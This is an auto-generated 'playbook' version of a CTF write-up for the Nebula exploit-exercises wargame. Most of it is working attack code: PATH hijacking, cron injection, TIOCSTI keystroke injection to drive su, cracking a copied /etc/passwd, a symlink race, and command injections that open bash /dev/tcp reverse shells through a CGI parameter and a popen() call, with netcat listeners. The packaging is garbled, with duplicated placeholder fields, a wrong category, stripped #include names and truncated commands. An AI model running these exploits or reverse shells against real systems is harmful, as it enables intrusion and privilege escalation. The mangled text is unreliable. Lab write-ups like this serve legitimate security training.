# nebula

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D5DF62B78543BBCD`
> Repository: mzet-/ctf-writeups
> Original path: exploit-exercises.com/nebula.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/exploit-exercises.com/nebula.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

$ echo -e '#!/bin/bash\n/bin/sh -c getflag' > ./echo; chmod +x ./echo; PATH=./:"$PATH" /home/flag01/flag01

## Concept

$ echo -e '#!/bin/bash\n/bin/sh -c getflag' > ./echo; chmod +x ./echo; PATH=./:"$PATH" /home/flag01/flag01

## Objective

Reproduce the documented solution for nebula and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Level 03
- Level 04
- Level06
- Level07

## Tools

curl, netcat, file, tshark, john

## Phases

### analysis: Level 03

Perform the documented Level 03 step.

Documented artifact:
#!/bin/bash

echo 'getflag > output2' > /home/flag03/writable.d/mz
echo 'Please wait while cron execute your command ...'
while [ ! -f /home/flag03/output2 ]; do sleep 1; done
cat /home/flag03/output2

### analysis: Level 04

My comments: My solution: $ echo -e '#include \n #include \n #include \n main(int argc, char *argv[]) { char c[512]; int i; sprintf(c, "%s\\n", argv[1]); for(i=0; i<strlen(c); ++i) ioctl(0,TIOCSTI,c+i);}' | gcc -xc -; (sleep 1; ./a.out DST=/home/flag04; ln -s $DST/token lnk; $DST/flag04 ./lnk) & su flag04 -c getflag -

Documented artifact:
# this won't work (cause su won't take password from stdin)
# echo `DST=/home/flag04; ln -s $DST/token lnk; $DST/flag04 ./lnk` | su -

# this also won't work on Ubuntu (why?)
# echo `DST=/home/flag04; ln -s $DST/token lnk; $DST/flag04 ./lnk` | sudo -u flag04 -S -s getflag

# so to automate it I had to use trick that I've learned from http://vladz.devzero.fr/002_su-stdin.php

### analysis: Level06

(remote exploit) This time one need to run it from external machine (not nebula machine) and provide IP address of nebula machine in IP variable (for me it is {target_ip}). My notes: Solution: $ IP={target_ip}; echo -e '#include \n #include \n #include \n main(int argc, char *argv[]) { char c[512]; int i; sprintf(c, "%s\\n", argv[1]); for(i=0; i<strlen(c); ++i) ioctl(0,TIOCSTI,c+i);}' | gcc -xc -; (sleep 1; ./a.out level06;) & scp level06@$IP:/etc/passwd ./; (sleep 1; ./a.out john ./passwd -

```text
IP=$1

read -r -d '' SRC 
#include 
#include 

main(int argc, char *argv[]) 
{ 
	char c[512]; 
	int i; 
	sprintf(c, "%s\n", argv[1]); 
	for(i=0; i<strlen(c); ++i) 
		ioctl(0,TIOCSTI,c+i);

	return 0;
}
EOF

echo "$SRC" | gcc -xc -
eval { sleep 1; ./a.out user1; } & su user1
#& scp level06@${IP}:/etc/passwd ./
```

### analysis: Level07

(remote exploit)

Documented artifact:
#!/bin/bash

# exploit usage: launch exploit from external machine as $1 provide IP to nebula machine

# standard payload to do the level (boring)
PAYLOAD=getflag

# more interesting approch (gives you reverse shell)
IP=$1
REVERSE_IP=$2
REVERSE_PORT=$3

#bash -i >& /dev/tcp// 0>&1
PAYLOAD2=bash%20%2Di%20%3E%26%20/dev/tcp/${REVERSE_IP}/${REVERSE_PORT}%200%3E%261

if [ -z "$1" ]
then
	echo "Usage: `basename $0`   "
	exit 1
fi

(sleep 1; curl http://${IP}:7007/index.cgi?Host=localhost%3B"${PAYLOAD2}") &
nc -l -p 2222 -vvv

### analysis: Level08

Perform the documented Level08 step.

Documented artifact:
# hex representation of "follow TCP stream" option on first (and only) stream in tshark:
$ tshark -z follow,tcp,hex,0 -r capture.pcap

# we see interesting string where dots are 0x7f (DELETE in ASCII):
backdoor...00Rm8.ate

# when we will treat dots as DELETEs (backspaces) we will get the password (we can simulate backspaces with '\b' with echo command):
$ echo -e "backdoor\b\b\b00Rm8\bate"
backd00Rmate

$ su flag08

### analysis: Level10

classic TOCTOU problem:

Documented artifact:
# listen for "file uploads":
$ while [ 1 ]; do nc -l 18211; done

# prepare symlink which alternately links to 'fileToWhichIHaveAccess' and to 'token' files:
$ echo 'fileToWhichIHaveAccess' > /home/level10/fileToWhichIHaveAccess
$ while [ 1 ]; do ln -sf /home/level10/fileToWhichIHaveAccess /tmp/lnk; ln -sf /home/flag10/token /tmp/lnk; rm /tmp/lnk; done

# execute vulnerable binary:
while [ 1 ]; do ./flag10 /tmp/lnk 127.0.0.1; done

### analysis: Level12

Vuln: Lack of input data validation of popen() parameter: One can simply inject os command (reverse shell for example):

Documented artifact:
prog = io.popen("echo "..password.." | sha1sum", "r")

### analysis: Level12 (command 2)

Vuln: Lack of input data validation of popen() parameter: One can simply inject os command (reverse shell for example):

Documented artifact:
{target_ip}$ nc -l -p 2222
victim$ echo "; bash -i >& /dev/tcp/{target_ip}/2222 0>&1" | nc 127.0.0.1 50001

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `exploit-exercises.com/nebula.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/exploit-exercises.com/nebula.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
